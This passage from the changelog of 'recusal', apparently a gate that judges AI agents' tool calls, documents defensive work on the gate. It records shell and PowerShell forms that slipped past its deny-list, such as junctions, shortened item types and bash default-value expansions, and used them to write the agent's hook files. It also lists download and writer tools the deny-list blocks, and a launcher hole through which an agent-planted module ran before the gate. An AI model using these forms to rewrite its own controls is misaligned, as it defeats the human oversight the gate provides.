    `MoveHere`, `CopyHere`, `InvokeVerb`), a download or a save by a method
    (`DownloadFile`, `Save`, `SaveAs`, `SaveToFile`), a method reached by reflection or
    `.PSObject.Methods`, and a property of an item set (`.Attributes`, `.IsReadOnly`, the
    three times). A line that names `Scripting.FileSystemObject` and gives one of its
    methods a variable or a call is refused whatever it names;
  - the writers outside the content commands: every `Export-` and `Save-` command,
    `New-ModuleManifest`, `New-FileCatalog`, `Start-BitsTransfer`,
    `Set-AuthenticodeSignature`, `Unblock-File`, `Remove-ItemProperty`,
    `Clear-ItemProperty`; any command given `-OutFile`, `-OutputAssembly`, `-OutputModule`,
    `-OutputFile`, `-OutputPath`, `-CatalogFilePath`, `-FilePath`, `-Destination`,
    `-DestinationPath` or `-HistorySavePath`; a download to a file by `curl`, `wget`, `iwr`
    or `irm`; `certutil`, `makecab`, `fsutil`, `esentutl`, `bitsadmin`, `extrac32`,
    `expand`, `compact` and `cipher`; Visual Basic's older `FileSystem` (`Kill`,
    `FileCopy`, `Rename`); a command looked up by `Get-Command` and run, or looked up by a
    pattern, a verb or a noun; and a junction to a path that ends in `..` (`src\..`);
  - a link whose item type is shortened, as PowerShell takes it: `-ItemType J` or `Junc`,
    `-it j`, `-Type S` (`ni -ItemType J -Path j -Target .codex; sc j\hooks.json x` made a
    junction and passed), found by a further review.

  The line is read once more with its types and hashtables written one way, beside the
  line as written, by one function the deny-list and the reader of names share. This
  refuses more ordinary lines too: `.Delete(x)` with any argument but `$false` or `0` and
  a `Delete` member read without a call on any object, `DeleteFolder`, and a read of a
  control file beside one of the new writers
  (`Get-Content .codex\hooks.json | Export-Csv out.csv`). `tools/pwsh_check.py` now writes
  the forms it can run in its throwaway folder: the type in each spelling, a member held,
  `.Delete.Invoke()`, an argument for recursion that is not `$true`, the parameters of a
  named member in another order, the working folder's setter and `+=`, `-s`, COM's
  `DeleteFile`, `CreateTextFile` and `DeleteFolder`, `Export-Alias` and a hashtable given
  whole, and a link with its item type shortened. The figures in the entries above are of
  the tool as it is now. Tested in
  `tests/test_deny_list_powershell_forms.py`: the 168 lines of the review and of this fix
  that must be refused and 93 that must pass (the same forms on ordinary files, reads,
  everyday work) are kept in `tests/fixtures/powershell_forms_cases.json`, judged and
  never run. Still not seen, and listed in the README: a hashtable the line never sets,
  builds in steps, copies, casts or nests another in; a default other than `-Recurse`; a
  listing made by another program or read from a file; a control folder under an ordinary
  folder of the one a recursive listing names; a method of another type or COM object
  with none of the names above; a command the line reaches without naming it; a
  program of its own that writes what it is given; and, found by the further review and
  passed on main as well: a control folder reached by a drive mapped onto it
  (`New-PSDrive`, `subst`), by `$ExecutionContext.SessionState.Path.SetLocation` or by a
  process started in it (`Start-Process -WorkingDirectory`); a listing piped into a second
  `Get-ChildItem` and then into a content writer; a variable set through the `variable:`
  drive; git's own writes (`git archive -o`, `git diff --output=`, `git bundle create`,
  `git format-patch -o`, `git init --template`, `git worktree add` and `git clone` into a
  control folder); and Windows' `replace`.
- **The deny-list passed five kinds of line that bash uses to write a protected path**, found
  by `tools/bash_check.py`:
  - a default-value form (`> ./${u:-.codex}/hooks.json`, and `${u-w}`, `${u:=w}`, `${u=w}`,
    `${u:+w}`, `${u+w}` on any name); `${u:=w}` also makes `$u` later in the line read as the
    word;
  - on Windows, a `\\` separator followed by an escaped letter (`./.codex\\conf\ig.toml`);
  - a wildcard loop item writing a new file in a protected folder
    (`for f in .c?dex; do ... > ./$f/hooks/new.py; done`): names in the folder that look like
    part of a protected path are now read as items too;
  - a `[[:punct:]]` class, whose range began with `!` and so was read as its opposite;
  - `[^Q]` in a word that also holds `$'...'`, where `^` was dropped as cmd's escape.
  Each is refused now, with a test for each line and its sibling spellings in
  `tests/test_bash_check_misses.py`. The README and `SECURITY.md` state the forms still read
  as written.
- **The deny-list's force-push check took seconds on a long run of `git push ` words.**
  It now reads the first `push` after each `git`, which matches the same lines; a test holds
  a 4,090-character run to under half a second.
- **The deny-list's git rules read a shell operator as the end of an option.** `git push
  origin -f;ls`, `git checkout .&&ls` and `git gc --prune=now;ls`, with no space before the
  operator, were passed: each rule ended its option at a blank or the end of the line only.
  A test now holds every command the deny-list refuses to the same ruling with an operator
  after it (`tests/test_codex_review5.py`).

## [0.19.3] - 2026-12-04

A PATCH release. **Existing Claude Code projects:** run `recusal init --repair-launcher` once in each
repository set up with `recusal init`, also after 0.19.2. The plugin's vendored copy is regenerated.

### Fixed

- **On Windows the gate could run on another Python than the one that was asked for recusal.** `py`
  follows the `#!` line of the gate file, so an upgrade in a virtual environment could leave the hook
  on an older recusal. Every launcher now starts the gate with `-u`, with which `py` does not follow
  that line. `doctor` names a launcher without it. If your gate needs a Python of its own, name that
  Python in the hook command: the `#!` line no longer chooses it.
- **`init` keeps an edit that is saved to `settings.json` or to the gate while it runs**, and so does
  `init --repair-launcher`. They stop and ask to be run again.
- **`init` and `mcp pin` refuse a file planted under the name of their temporary file.**

## [0.19.2] - 2026-12-04

A PATCH release. **If `recusal init` installed your Claude Code hook, upgrade
and then run `recusal init --repair-launcher` in each project:** the launcher is in the project's own
settings, and an upgrade does not change it. Move the GitHub Action to `v0.19.2`. The kernel's fold
and the rules of every policy do not change. The plugin's vendored copy is regenerated.

### Security

- **The hook's launcher ran Python files from the project directory.** While it looked for an
  interpreter that has recusal, it imported from that directory first, so a file an agent had
  written there under the name of a standard module ran on the next call, before the gate was
  asked. `SECURITY.md` said this was closed, and for the launcher it was not. `doctor` reports an
  older launcher as an ERROR. The launcher also clears `PYTHONPATH`, where an empty or relative
  entry names the project directory, and so does the Claude Code plugin's. **If `PYTHONPATH` is the
  only way your interpreter finds recusal, install recusal in it**, or the repaired hook refuses
  every call.
- **The GitHub Action ran `python -m recusal` in the checkout it was judging**, so a `recusal.py` in
  a pull request could answer in its place. It now imports nothing from there, and
  does not use `PYTHONPATH`.
- **On Windows the hook read its event in the system's code page, not as UTF-8.** A path with a
  letter outside ASCII was judged as another path, so a link with such a name could lead to a
  protected file.
- **`mcp pin` read the configuration twice**, so a command could change between the approval and
  the launch. It is read once.

### Fixed

- **`verdict` passed failures that did not count:** one that names no severity, one whose `status`
  and `passed` disagree, and one hidden by a key given twice. Each is refused with exit 2. The first
  two are still accepted with `--lenient`.
- **`doctor` passed a gate that could refuse nothing**, a hook narrowed with `if`, and a project
  whose `settings.local.json` turns hooks off.
- **An error a command cannot answer is exit 2**, where a traceback gave 1, which means RETRY.
  Text the console cannot show is escaped, and `-` is read as UTF-8.
- **`init` and `--repair-launcher` write a whole file or none.** A read-only file is refused,
  and so is a read-only manifest by `mcp pin --update`.
- **`mcp --from`** no longer counts instructions a dump does not hold as observed, and refuses one
  page of a longer tool list. A strict pin refuses a relative command for a server that sets a `cwd`.
- **The Action fails where `expect-head` is set and `audit-log` is not.**
- **Every reader of an audit log ends a line, and reads one, in the same way.** A log with mixed line
  endings, or whose last line ended in some Unicode spaces, verified, and the next entry broke it.
- **`audit verify` reports the head of what it verified**, from one read. It refuses an entry that
  names a key twice, reports a number too long to read as a broken line, and reads again a log
  that was written to meanwhile.
- **`audit repair` exits 2 where the shortened file could not be synced.**
- **An append reads the head and writes the entry through one file handle**, so a log renamed
  meanwhile keeps its own entry. On Windows such a rename can be refused while an entry is
  written. A log that cannot be opened is an error and not a new log. With `fsync=True`, a new log's
  directory is synced too.
- **A correction names its entry by hash too** (`supersedes_hash`). Where the log was renamed
  between the two, the number alone could name the correction itself.
- **`audit repair` keeps every complete record of a log whose lines end in a lone carriage return.**
- **After a sink fails, `entries` and `last_hash` include the entry the file holds.**

## [0.19.1] - 2026-12-03

A PATCH release of the kernel: documentation and package metadata only. Under `recusal/` only the
version string changes. The plugin's vendored copy is regenerated.

### Changed

- **The project page on PyPI is the current README.** It opens with what Recusal does, and lists
  the nine adapters.
- **The contact address is `recusalio@gmail.com`**, in the package metadata and the code of
  conduct. Each adapter's page on PyPI shows it from that adapter's next release.

## [0.19.0] - 2026-12-03

A MINOR release of the kernel under `STABILITY.md`: it adds a subcommand and an option.
Under `recusal/` the changed modules are `recusal.audit`, the evaluator behind `decide`,
the command line and the version string. No check and no reading of a tool changes, so no
adapter needs a release with it. The plugin's vendored copy is regenerated.

### Added

- **`recusal audit repair <log>`: recover an audit log that ends in an incomplete record
  ([#226](https://github.com/philpaz/recusal/issues/226)).** It preserves the
  original bytes in a timestamped, exclusive `.damaged` backup, removes only an incomplete
  final record, and strictly verifies the remaining log. If verification fails, the
  truncated file and backup stay in place for investigation. The append lock is held from
  the backup to the end of verification, and the backup is on disk before the log is
  truncated. Tests cover refusal shapes, the lock, a log that changes during the repair,
  backup and truncation errors, verification failure, and a successful subsequent append.
  Thanks to @hananbahi527 for the command.
- **`recusal audit verify --print-head`: the verified head as `COUNT:HASH`
  ([#350](https://github.com/philpaz/recusal/issues/350)).** One line and nothing else, in
  the form `--expect-head` takes, printed only for a log that verifies. Thanks to
  @hananbahi527 for the work (#372).

### Fixed

- **The audit log says deny where the caller was told deny.** Where a sink, or the disk
  sync of `fsync=True`, failed after an entry was written, `decide` and the Claude Code hook
  denied the call, as documented, and the entry on record still said `allow` or `defer`. A
  second entry now follows it with the deny, the reason and `supersedes_seq`, the `seq` of
  the entry it corrects. It goes to the local log and to the sinks that took the first
  entry, so a slow one among those is waited for twice: give a hook's registered timeout
  room for it. The sink that failed is not asked again, so it may hold the first entry
  alone. If the second entry cannot be written either, the call is still denied and the
  first entry stands alone; if only its disk sync fails, it is in the local log alone.
- **The error for an incomplete final record names `recusal audit repair`.**

## [0.18.2] - 2026-12-01

A PATCH release of the kernel under `STABILITY.md`: it adds no public name and changes no
class or base. `judge_tool` and `judged_parameters` refuse one more shape, and only where
a framework passes arguments by position ahead of the judged ones (`leading` more than
0): a fix, under Security. Under `recusal/` the changed module is `recusal.invocation`,
and the version string. The plugin's vendored copy is regenerated. One adapter hands the
kernel a leading argument, `recusal-openai-agents`, whose 0.2.7 (under Unreleased)
requires this release; no other adapter changes with it. Prepared on Windows, on Python
3.12.5 and 3.10.22. The change was reviewed before release.

### Security

- **Kernel: a wrapper that restates the parameters of a function a framework passes a
  leading argument to (a run context) is refused where it could pass the judged values on
  without that argument and run each one place off (rule L of `judge_tool`).**
  - *What was read.* With `leading=1`, 0.18.1 read `@functools.wraps(lookup) def
    wrapper(ctx, table, limit=10): return lookup(table, limit)` over `def lookup(ctx,
    table: str, limit: int = 10)`: rule K reads a wrapper's leading places under the
    function's names for them, so the wrapper's signature is the function's own. Called
    with the context first, by position, it ran `ctx="t"`, `table=5`, `limit=10` for the
    judged `{table: "t", limit: 5}`, at either call style: the wrapper hands the values on
    by position whichever way it receives them. `recusal-openai-agents` 0.2.5 and 0.2.6
    gated it; 0.2.6 stated it as open on its page, and the review log recorded it for the
    kernel. Over a method's object the same wrapper was refused already (rules R3 and
    R4).
  - *The rule.* Rule L asks R3 and R4 of the `leading` arguments, over the tool's own
    walk, at every call style, where `leading` is more than 0 and a level of the walk but
    the innermost, and but a `functools.lru_cache` that calls the function it names, has a
    positional parameter. With `F` the innermost level, `later` its positional parameters
    after the first `leading`, `R` as for R3 (the most named parameters of a level but the
    innermost, or `leading` where that is more, plus the values bound by position on the
    way, less one) and `r = min(R - leading + 1, len(later))`: the tool is refused where
    `r` is more than 0 and `later[r - 1]` has a default, or where `R - leading + 1` is
    more than `len(later)` and a keyword-only parameter of `F` has a default. Those are
    the places a wrapper that passes the values on without one of the leading arguments
    leaves to run at a default. The refusal is `ObjectDropped`, with `place` the
    function's name for the last leading place, `names` the parameters a call can pass on
    after it and `filled` the one left to its default; the reason says the wrapper cannot
    be read to hand the argument on, and to write it with `*args` and `**kwargs` alone and
    hand them all on, or to register the function without the decorator. It is asked after
    every rule 0.18.1 asks, so no tool 0.18.1 refuses is refused for another reason.
  - *Refused although it runs correctly:* the same wrapper handing the context on (`return
    lookup(ctx, table, limit)`). A signature cannot tell the two apart, as for a method's
    object.
  - *Still read*, each held by a test at `leading=1` and every call style: the function
    alone; a pass-through (`def wrapper(*args, **kwargs)`), alone or two deep, and over a
    method that takes the context after the object; `functools.lru_cache` over the
    function; and a restating wrapper over a function that gives no parameter after the
    context a default, where a wrapper that drops the context fails the call with a
    `TypeError` and runs nothing. Not asked, as for a method's object: a wrapper that
    names no positional parameter, so a pass-through whose body drops `args[0]` is not
    seen; the rule reads signatures, not bodies. R1 and R2 are not asked of a leading
    argument: the shown signature holds the leading places positional
    (`_NO_LEADING_PLACE`), and rule K already refuses a wrapper that names the context
    over a function that takes `*args` after it.
  - *Who it changes.* `judge_tool` and `judged_parameters` are asked with `leading` more
    than 0 by one adapter, `recusal-openai-agents`, where the SDK's schema says the
    function takes its run context (`leading=1 if takes_context else 0`). The registry of
    `tests/test_adapter_conformance.py` names `KEYWORD` and no leading argument for
    `recusal-google-adk` and `recusal-openai`, which call `judged_parameters` with
    `leading` 0; the other adapters do not call it.
  - *Tests.* `tests/test_invocation.py` has nine `test_l_` tests: the wrapper that drops
    the context refused at `KEYWORD`, `POSITION` and None, with its `place`, `names` and
    `filled`, and read with no leading argument; the one that hands it on refused; the one
    over a function with no default read; a keyword-only default left behind; two leading
    arguments; a cache over the wrapper; and the shapes above that stay read. The kernel's
    shared table (`tests/conformance/shapes.py`) has three rows more, each with a leading
    context: `ctx-restating-drop` and `ctx-restating-handon`, refused at both call styles,
    and `ctx-restating-drop-required`, read, whose call fails. Each adapter's reading
    conformance file names them.
  - *Measured.* Each differential below was run on Python 3.12.5 on Windows, on the code
    before this change (`aed75f1`, `recusal` 0.18.1) and after it, through the adapter's
    real entry points; a finding is a tool the released adapter refused and the newer code
    reads, a value judged otherwise, or a tool that runs otherwise.
    - `python tools/differential/openai_agents.py --summary` (against
      `recusal-openai-agents` 0.2.5), beside `openai-agents` 0.24.0 and 0.26.1, with the
      same counts beside each and through both routes: no finding before or after. Newly
      refused: 17 rows of the table before, 19 after (the two refused rows added); over a
      run context 494 before, 606 after (the 112 more: 28 ran as judged, 18 raised and 66
      ran a value no policy judged under 0.2.5); of the families 796 before, 832 after
      (the 48 calls of the new context-restating family: 18 ran as judged and 18 ran a
      value no policy judged are refused, 12 are read). The generated stacks (210,600
      calls) and the stacks over a positional-only parameter (5,328) count the same before
      and after. The adapter's test files: 1,574 checks before, 1,598 after, 126 newly
      refused (from 110), none read that the released gate refused.
    - `python tools/differential/openai.py --summary` (against `recusal-openai` 0.2.3,
      `openai` 3.49.0) and `python tools/differential/google_adk.py --summary` (against
      `recusal-google-adk` 0.2.2, `google-adk` 2.14.0), each of which asks the kernel with
      `leading` 0: no finding before or after, and every count the same but the three rows
      the table gained, refused by both (31 and 34 rows refused by both; 38 and 41 for the
      ADK at either setting), and the calls the test files make of them (2,550 and 2,556;
      732 and 738), each refused by both.

## [0.18.1] - 2026-11-30

A PATCH release of the kernel under `STABILITY.md`: it adds no public name and changes no
class or base, and no exit code or JSON shape for input the readers could already parse.
JSON nested too deeply for the parser is now refused by every reader of a file an operator
supplies, the way that reader already refuses a file it cannot parse (a fix, under Fixed).
Under `recusal/` the changed modules are `recusal.__main__`, `recusal.audit`,
`recusal.authorization`, `recusal.mcp`, `recusal.mcp_fetch` and
`recusal._manifest_policy`, and the version string; `recusal.invocation` is unchanged. The
plugin's vendored copy is regenerated. No adapter changes with it. Prepared on Windows, on
Python 3.12.5 and 3.11.1, and in Linux containers on Python 3.9.25, 3.10.22, 3.13.18,
3.14.10 and 3.15.0rc3; not released until its tag says so.

### Fixed

- **Kernel: JSON nested too deeply to parse fails closed, on the command line and in the
  library's readers.** `json.loads` raises `RecursionError` on input nested past what it
  can read, and `RecursionError` is not a `ValueError`. Every reader of a file an
  operator supplies caught `ValueError` (or `json.JSONDecodeError`) only. Reproduced on
  0.18.0, on Python 3.11.1 and 3.12.5, with a file of 100,000 `[`: `recusal verdict`,
  `recusal audit verify`, `recusal mcp pin --from`, `recusal mcp pin --claude-config`
  and `recusal mcp verify --manifest` each ended with a traceback and exit 1, with
  nothing on standard output, under `--json` too. No command exited 0 on such a file:
  every exit was nonzero. What was wrong is what the code means. Exit 1 is RETRY for
  `verdict`, "needs review" for `mcp pin` and "broken" for `audit verify`, and
  `mcp verify` documents no exit 1 at all, where each command promises exit 2 and a
  `FAIL (failed closed)` line (with `"failed_closed": true` under `--json`) for input it
  cannot read. The PreToolUse hook already denied such an event
  (`malformed PreToolUse event`), and the reader of a server's messages already refused
  one (`McpFetchError`); neither changes. One consequence for a gate that records to an
  audit log is stated under `recusal.audit` below.
  - *How deep is too deep is the interpreter's, and from Python 3.14 the stack's.* The
    kernel sets no depth of its own in these readers, so "too deep" means deeper than
    `json.loads` reads where it is called. Measured with `python -c "import json;
    json.loads('['*N+']'*N)"`: Python 3.11.1 reads N = 990 and not 1,000, and 3.12.5
    reads 2,900 and not 3,000 (both on Windows); in the `python:3.13-slim` image 3.13.18
    reads 9,995. Python 3.14.10 and 3.15.0rc3 (the `python:3.14-slim` and
    `python:3.15-rc-slim` images) read as deep as the stack of the thread allows: about
    52,150 levels on a stack of 8 MB, 104,580 on 16 MB and 419,160 on 64 MB, and with
    the stack unlimited they read 6,400,000 levels, the deepest tried, with no refusal.
    So the file of 100,000 `[` above is not too deep everywhere: on the Linux runners of
    this project's CI, Python 3.14 and 3.15 read it to its end, and `recusal verdict`
    answered exit 2 for what it found (`findings are not valid JSON: Expecting value`
    for the file cut off, `evidence rejected: cannot coerce list into a Finding` for the
    one closed), as 0.18.0 does there. That is the reader's ordinary answer and this
    release does not change it. Past its own limit each of those interpreters raises the
    same `RecursionError`, and everything below is about input past the limit of the
    interpreter that reads it. A file nested between two interpreters' limits is read
    by one and refused by the other; before this release it was read by one and a
    traceback on the other.
  - *`recusal verdict`* (a file, or `-` for standard input): exit 2,
    `FAIL (failed closed) - findings are nested too deeply to parse`, and under `--json`
    the fail-closed object with that message. Before: a traceback and exit 1.
  - *`recusal mcp pin`*: a `--from` file or a `--claude-config` file nested too deeply
    is exit 2, `could not observe the catalog: PATH is nested too deeply to parse` or
    `could not read the configuration: PATH is nested too deeply to parse`, and no
    manifest is written. With `--update`, an existing manifest nested too deeply is
    replaced whole, as an existing manifest that does not parse already was. Before: a
    traceback and exit 1 in each case.
  - *`recusal mcp verify`*: a manifest nested too deeply is exit 2,
    `no usable manifest at PATH (manifest is nested too deeply to parse)`, and a `--from`
    or `--claude-config` file nested too deeply is exit 2, `could not observe the
    catalog`. Before: a traceback and exit 1.
  - *`recusal audit verify`: exit 1, a broken log, with the line named.* A nonblank line
    nested too deeply to parse is reported as `N nonblank line(s) are nested too deeply
    to parse (line ...) - a line this verifier cannot read is not a verified entry`, in
    `problems` under `--json`, with `"intact": false` and `"exit_code": 1`. This was
    decided, not left to fall out. Exit 2 is this command's code for a log it could not
    read at all (missing, permission denied, not UTF-8) or a malformed `--expect-head`.
    Here the file was read, every other line was verified, and one line is a record the
    verifier cannot read: that is what the command and `verify_file` already say of a
    line that is not JSON (the command's own words: "a nonblank line that does not parse
    as JSON counts as a break"), and the library's verifier, which the command calls,
    has two answers, intact and not. The line is named apart from the lines that are not
    JSON because it may be valid JSON: the message says what was found and no more. The
    count of entries printed is of the lines that were read, as it is beside a line that
    is not JSON. Both codes are nonzero, and the `recusal` GitHub Action stops on either.
  - *`recusal.audit`.* `verify_file` answers `(False, problems)` with the problem above
    and no longer raises. `load`, a log opened on a file (`AuditLog(path)`, with either
    `resume`) and the tail read before an append skip such a line, as they skip a line
    that is not JSON, and no longer raise; `AuditLog(path, verify_on_open=True)` raises
    `AuditIntegrityError` with the verifier's problem. An append onto a file whose
    unterminated final line is nested too deeply to parse raises `AuditFramingError`
    before a byte is written: bytes that cannot be parsed cannot be shown to be a
    complete record. That error's message calls the bytes "not valid JSON", which for
    such a fragment means this reader could not parse them. Before: `RecursionError` from
    each.
  - *A consequence of skipping, for a gate that records to a log: one refusal 0.18.0
    made by raising is gone.* A hook that opens a log (`AuditLog(path, resume="tail")`,
    the recipe in the README and the cookbook, or `resume="full"`) raised on 0.18.0 when
    the file held a terminated line nested too deeply, so every call through that gate
    was refused until the file was repaired. On 0.18.1 the line is skipped, the decision
    is recorded after it, and a call the policy passes is allowed. That is what both
    versions do with a terminated line that is not JSON, and the reason is the one the
    tolerant reader gives: one damaged line must not stop a gate from recording. What
    refuses is unchanged: an unterminated final line (`AuditFramingError`, so the hook
    denies), a log opened with `verify_on_open=True`, and `recusal audit verify`, which
    reports the file as broken. The gates this project ships (`recusal init`, the
    plugin) open no log. Held by
    `test_a_gate_recording_to_a_log_treats_such_a_line_as_it_treats_one_that_is_not_json`.
  - *`recusal.audit.verify`: an entry too deep to hash is named.* An entry the parser
    read can still be nested too deeply to serialize for its hash, and `verify` raised
    `RecursionError` there, through `verify_file` and `recusal audit verify` as well. It
    now reports `entry I (seq N): nested too deeply to hash - its content cannot be
    checked` and goes on to the next entry. Found on Python 3.11.1 by the sweep named
    below, at a line nested 950 deep. Under the limit, which of the two problems is
    named for the same line (too deep to hash, or a hash that does not match) depends on
    how deep the caller already is; the answer is not intact either way.
  - *`recusal.mcp.load_manifest` and `recusal.mcp_fetch.servers_from_claude_config`*
    raise `ValueError` (`manifest is nested too deeply to parse`,
    `PATH is nested too deeply to parse`), as each already does for a file that is not
    JSON. Before: `RecursionError`.
  - *`recusal.mcp.manifest_policy`.* The policy returns its `mcp_manifest_unavailable`
    CRITICAL finding for a manifest nested too deeply, does not reach the wrapped
    policy, and records no manifest digest. Before: the policy raised `RecursionError`
    in place of returning a finding. The hook refused on that exception as on any other;
    a caller that asks the policy directly got the exception.
  - *`recusal.authorization.DecisionReceipt.from_json`* raises `ValueError` for a
    document nested too deeply to parse (`not a receipt document: nested too deeply to
    parse`), for a body the parser reads and the walk that freezes it cannot follow
    (`malformed receipt body: nested too deeply to read`), and for a body that walk
    follows and the checks after it cannot (`malformed receipt body: nested too deeply
    to validate`: a body of nested objects 500 deep is one, since the checks take more
    frames for each level than the walk does). Before: `RecursionError` from each, where
    the docstring says `ValueError`. Not covered: a receipt built in memory with
    `build`, `validate_receipt_body` and `DecisionReceipt.verify()` on a deep body
    handed to them directly (each can still raise `RecursionError`), and `repr` or `==`
    of a receipt whose findings carry deep context; none of them reads a file.
  - *`recusal init`, `recusal init --repair-launcher` and `recusal doctor`.* A
    `settings.json` nested too deeply to parse is `unparseable`: `init` and the repair
    refuse to edit it (exit 1, the file untouched; `init` prints the entry to add by
    hand, as for any file it refuses), and `doctor` reports `hook_registered` as failed
    (exit 2). So is a `settings.json` the parser reads and the encoder cannot write
    back: `init` and the repair rewrite the file with `json.dumps(..., indent=2)`, which
    raised `RecursionError` on values the parser had read. Found by the review of this
    change, of commit `47016b2`: on 3.12.5 a `settings.json` holding a key nested from
    about 1,000 to about 3,000 levels ended `init` with a traceback and exit 1, and the
    repair too where the file registers `PreToolUse` hooks (without them the repair
    answers "no PreToolUse hooks registered" before it writes anything, on 0.18.0 as
    now); not on 3.11.1, whose parser stops near 1,000 itself. Before, in each case:
    `RecursionError`. `init` writes the gate script before it reads the settings, as it
    does beside any settings file it then refuses; that order is not changed.
  - *`recusal init` and the repair write back no `settings.json` nested past 1,000
    levels.* Both rewrite the whole file with indentation, so what they write grows with
    the square of its depth. Up to Python 3.12 the encoder stopped near 1,000 levels, at
    the recursion limit, and nothing larger than about 2 MB could be written. On 3.13
    it follows the parser to nearly 10,000 levels: in the `python:3.13-slim` image
    (3.13.18), `merge_settings` of 0.18.0 wrote 8 MB for settings 2,000 levels deep,
    50 MB for 5,000 and 200 MB for 9,990. From Python 3.14 the parser reads tens of
    thousands of levels and the encoder follows it there too, so the same command wrote
    gigabytes: a run of these tests that handed `init` settings nested about 52,000
    deep on 3.14.10 used 30 GB of memory before it was stopped. That is what this item
    changes. Settings are now measured before they are encoded, by a walk that keeps its
    own stack and does not recurse, and a file that holds an object or an array more
    than 1,000 levels down (`SETTINGS_MAX_DEPTH`, the outermost being level 1) is
    `unparseable`: the existing status, exit 1, the file untouched, on every
    interpreter. Settings people write nest a few levels. Nothing that merged on Python
    3.12 or earlier is refused: called from a script, `merge_settings` writes settings
    994 levels deep on 3.11.1 and 995 on 3.12.5 (2.0 MB) and not one level more, the
    encoder refusing first. On 3.13 and later, settings nested from 1,001 levels to the
    parser's limit merged on 0.18.0 and are refused now: on 3.13.18, 3.14.10 and
    3.15.0rc3 this release writes 1,000 levels and refuses 1,001. The handler for the
    encoder stays, so in the last levels under the bound the answer is still the
    interpreter's (refused up to 3.12, written from 3.13). Held by
    `test_settings_past_the_bound_are_refused_before_anything_is_encoded`, which makes
    `json.dumps` fail the test if it is called past the bound and counts its calls at
    the bound and under it, and by
    `test_the_walk_that_measures_settings_counts_levels_and_does_not_recurse`. With the
    bound taken out, the first fails on 3.12.5 and passes on 3.11.1, whose parser reads
    no settings past it.
  - *The tests.* `tests/test_deep_nesting.py` holds each reader on input the parser
    refuses, both closed and cut off, at a depth found on the interpreter and the stack
    it runs on (`tests/nesting.py`: twice the first of 100,000, 400,000, 1,600,000 and
    6,400,000 levels that `json.loads` refuses, and a test that the parser does refuse
    it). `verdict` (a file and standard input), `audit verify`, `mcp pin --from` and
    `mcp verify --manifest` are also run as processes, so the stream a traceback is
    written to is read. Because a step after the parse can fail where the parse did
    not, three sweeps call the readers under the limit, with the nesting written as
    arrays, as objects and as the two in turn: at 14 fixed depths from 100 to 30,000;
    at each level from 40 under the parser's limit to 4 over it (every eighth level
    where the limit is past 5,000) and at 14 shares of it from 0.2 to 1.5; and, for a
    receipt and for settings, at the levels up to 60 past the recursion limit (a receipt
    at every one; settings at every level from 30 under the bound of 1,000 on, and at
    every twenty-fifth under that). The settings handed to `init` and the repair are the
    nesting alone, the nesting under a key, and the nesting under a key beside a
    `PreToolUse` list, the one form the repair edits. Past the bound the readers of
    `settings.json` are called at every level of every sweep, since they refuse before
    they encode; under it, where they write the file and are slow, the second sweep
    calls them at the shares, at the limit and at every tenth level. Of the file's 92
    tests, 82 fail on the code of 0.18.0 on Python 3.12.5 and 83 on 3.11.1;
    those that pass there are the hook's two, the test that the depth is one the parser
    refuses, and the shallowest depths of the first sweep. With the handler around
    either `json.dumps` taken out, tests fail on 3.12.5 and none on 3.11.1, where the
    encoder refuses nothing the parser read. Under CI the test that the depth is one
    the parser refuses fails where no depth is refused, so the tests that need one
    cannot all be skipped on a run that reads as passed.
  - *The fuzz harnesses.* `fuzz/README.md` states "`verify_file` answers and never
    raises; `load` never raises" and "`load_manifest` returns an object or raises
    `ValueError`, nothing else". Neither held for this input, and no seed or mutation in
    `tests/test_fuzz_harnesses.py` was deep enough to show it. A test there now feeds
    such input to each of the four harnesses that read JSON; it fails on 0.18.0 for
    `fuzz_audit_verify` and `fuzz_mcp_manifest`. The contracts as written are unchanged.
  - *What is not changed, and what is not known.* The bound above is on settings only:
    the other readers keep the interpreter's limit. `MemoryError` is not handled
    anywhere in these readers: no test produces one. Where the stack is unlimited,
    Python 3.14.10 refused no depth tried, so the tests that need a depth the parser
    refuses are skipped there and say so (and fail under CI, as said above); the sweeps
    at fixed depths still run. Windows on Python 3.14 has run none of this outside CI.

## [0.18.0] - 2026-11-28

A MINOR release of the kernel under `STABILITY.md`, from the pull request [#345](https://github.com/philpaz/recusal/pull/345): the
first part of the move that gives every adapter one reading of a tool. `recusal.invocation`
adds `judge_tool`, `judged_parameters` and `refusal_reason`, the call styles `KEYWORD` and
`POSITION`, and four classes only `judge_tool` raises (`ObjectDropped`, `KindDiffers`,
`HeldObjectDropped`, `UnjudgedParameter`). The existing functions keep the verdict and the
class 0.17.2 gives; two kinds of text in their messages change, under Changed: the advice
of a `BoundArgumentKept` to take the bound argument under the function's name, and the
words of an error the kernel did not write. No adapter uses the new names yet, and no
adapter changes with it. Under `recusal/` nothing but `recusal.invocation` and the version
string changed, and the plugin's vendored copy of it is regenerated.

### Added

- **Kernel: one reading of a tool for every adapter, in `recusal.invocation`.** From the
  pull request [#345](https://github.com/philpaz/recusal/pull/345), which opens the move (PR 1 of it: the kernel only). No
  adapter uses it yet: each moves to it in a pull request of its own, which raises its
  floor to `recusal>=0.18.0`. Until now each adapter asked of a tool, beside the kernel's
  walk, rules of its own copy (a bound object past a wrapper, a wrapper's kinds, a held
  wrapper that names an object's place), and the copies drifted. These names, each public
  from 0.18.0 by being named here (`STABILITY.md`, "Adapter packages"), hold the union of
  those rules in the kernel:
  - `judge_tool(func, skip=(), *, call_style=None, leading=0, by_name=False)`: None where
    a gate can judge a call to `func`, otherwise `(refusal, reason)`, the refusal as an
    instance of its class and the reason `refusal_reason` gives for it. It makes one walk
    (`reached_parameters`, whose refusals come first, with the class they have there) and
    then asks, of every callable a call passes through: for a bound method, the walk of
    its function with the object unbound (refused where that walk refuses), and where a
    wrapper under the method names a positional parameter, whether a wrapper that keeps
    the object would leave a parameter with a default, or a keyword-only one, to run at
    its default, or would take the function's parameters under another kind; for a
    `functools.partial` that binds by position, under every call style, whether it
    carries a `__wrapped__`, whether a wrapper under it names a parameter, and whether it
    binds a positional-only parameter of a function that takes `**kwargs`; for a call by
    position, whether a method or a partial over a `functools.wraps` wrapper puts its
    bound value in a place not named `self` or `cls`; of every wrapper, whether it takes
    the function's parameters under another name, kind, order or default, or leaves one
    out, and whether a level that names a parameter is, name for name and kind for kind,
    the signature the tool shows (the names in `skip` left out of both, the places of
    the arguments passed ahead of the judged ones kept in both, so that a decorator that
    names a run context and forwards the rest is refused, as `recusal-openai-agents`
    0.2.4 refuses it today); and of what every callable on the way holds, whether a held
    `functools.wraps` wrapper takes in its leading places the names the function has for
    an argument bound on the way (the object of a method, a partial's positional
    arguments, a run context) and names a parameter after them. A held wrapper whose
    parameters cannot be read from a code object (a `__call__` that is not a plain
